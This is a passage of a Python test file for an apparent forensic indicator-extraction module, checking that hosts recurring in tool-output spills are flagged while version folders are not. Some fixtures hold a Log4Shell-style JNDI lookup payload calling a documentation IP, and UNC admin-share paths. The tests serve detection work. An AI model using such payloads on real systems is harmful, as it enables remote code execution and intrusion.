    assert [d["value"] for d in _demand(entries)[0]] == [_C2]


@pytest.mark.parametrize("arm", ["cut", "gone", "over_scan_cap", "whole"])
def test_a_narrow_call_the_scan_did_not_read_whole_singles_out_nothing(tmp_path, monkeypatch, arm):
    # Three calls that show five of a dense kind's thirteen members count
    # as narrow only when the scan read them whole: an excerpt cut at
    # TRACE_EXCERPT_CHARS with no spill, a spill file gone, or a spill over
    # the scan's byte bound shows only part of what the call printed.
    from core import ioc_pivots
    from core.execution_log import TRACE_EXCERPT_CHARS
    listing = _listed("rw", 13)
    shown = " ".join(listing[:5])
    narrow = []
    for r in range(3):
        call = _tc(9 + r, shown)
        if arm == "cut":
            call["stdout_excerpt"] = (shown + " " + "x" * TRACE_EXCERPT_CHARS)[:TRACE_EXCERPT_CHARS]
        elif arm == "gone":
            call["stdout_file"] = str(tmp_path / f"gone{r}.txt")
        elif arm == "over_scan_cap":
            spill = tmp_path / f"spill{r}.txt"
            spill.write_text(shown)
            call["stdout_file"] = str(spill)
        narrow.append(call)
    if arm == "over_scan_cap":
        monkeypatch.setattr(ioc_pivots, "_SPILL_SCAN_CAP", 16)
    demand = {d["value"] for d in _demand([_tc(i, " ".join(listing)) for i in range(1, 5)] + narrow)[0]}
    assert demand == (set(listing[:5]) if arm == "whole" else set())


_VERSION_DIR = r"C:\Program Files\Vendor\9.4.212.3\x.exe"


def _three(tmp_path, line):
    return [_spill_call(tmp_path, i, [line], args=f'{{"file": "{n}.bin"}}') for i, n in ((1, "a"), (2, "b"), (3, "c"))]


def test_a_version_folder_recurring_in_spills_is_no_address(tmp_path):
    vals = [d["value"] for d in unrecorded_evidence_indicators(_three(tmp_path, _VERSION_DIR), None, min_calls=3)]
    assert "9.4.212.3" not in vals


@pytest.mark.parametrize("line", [r"\DEVICE\MUP\203.0.113.45\SHARE\X.EXE", "${jndi:ldap://203.0.113.45:1389/a}"])
def test_a_host_in_a_network_path_recurring_in_spills_is_demanded(tmp_path, line):
    vals = [d["value"] for d in unrecorded_evidence_indicators(_three(tmp_path, line), None, min_calls=3)]
    assert "203.0.113.45" in vals


@pytest.mark.parametrize("path, demanded", [(_VERSION_DIR, False), (r"\\203.0.113.45\C$\x.exe", True)])
def test_json_record_rows_read_an_escaped_separator_as_one(tmp_path, path, demanded):
    # A spill read whole is swept over its rows: a record row is written as
    # JSON, its separators doubled.
    import json
    entries = []
    for i in range(1, 4):
        spill = tmp_path / f"r{i}.json"
        spill.write_text(json.dumps({"success": True, "entries": [{"path": path, "n": i}]}))
        entries.append({"type": "tool_call", "call_id": i, "success": True, "cmd": "", "stdout_excerpt": "{",
                        "stdout_file": str(spill)})
    vals = [d["value"] for d in unrecorded_evidence_indicators(entries, None, min_calls=3)]
    assert ("203.0.113.45" in vals) is demanded
    assert "9.4.212.3" not in vals


@pytest.mark.parametrize("form", ["json", "csv"])
@pytest.mark.parametrize("share, demanded", [(None, False), (r"\\203.0.113.45\C$", True)])
def test_an_event_records_payload_is_read_at_its_own_escape_depth(tmp_path, form, share, demanded):
    # An event-log parser's row holds the event's data as a JSON string
    # (Payload), so a path inside it is escaped once more than the row.
    import csv
    import io
    import json
    data = [{"@Name": "Image", "#text": _VERSION_DIR}] + ([{"@Name": "ShareName", "#text": share}] if share else [])
    entries = []
    for i in range(1, 4):
        row = {"TimeCreated": f"2031-03-0{i} 10:00:00", "EventId": 1, "ExecutableInfo": _VERSION_DIR,
               "Payload": json.dumps({"EventData": {"Data": data}})}
        if form == "json":
            spill = tmp_path / f"e{i}.json"
            spill.write_text(json.dumps({"success": True, "entries": [row]}))
            entries.append({"type": "tool_call", "call_id": i, "success": True, "cmd": "", "stdout_excerpt": "{",
                            "stdout_file": str(spill)})
        else:
            buf = io.StringIO()
            writer = csv.DictWriter(buf, list(row))
            writer.writeheader()
            writer.writerow(row)
            entries.append(_spill_call(tmp_path, i, buf.getvalue().splitlines(), args=f'{{"file": "e{i}.evtx"}}'))
    vals = [d["value"] for d in unrecorded_evidence_indicators(entries, None, min_calls=3)]
    assert "9.4.212.3" not in vals
    assert ("203.0.113.45" in vals) is demanded
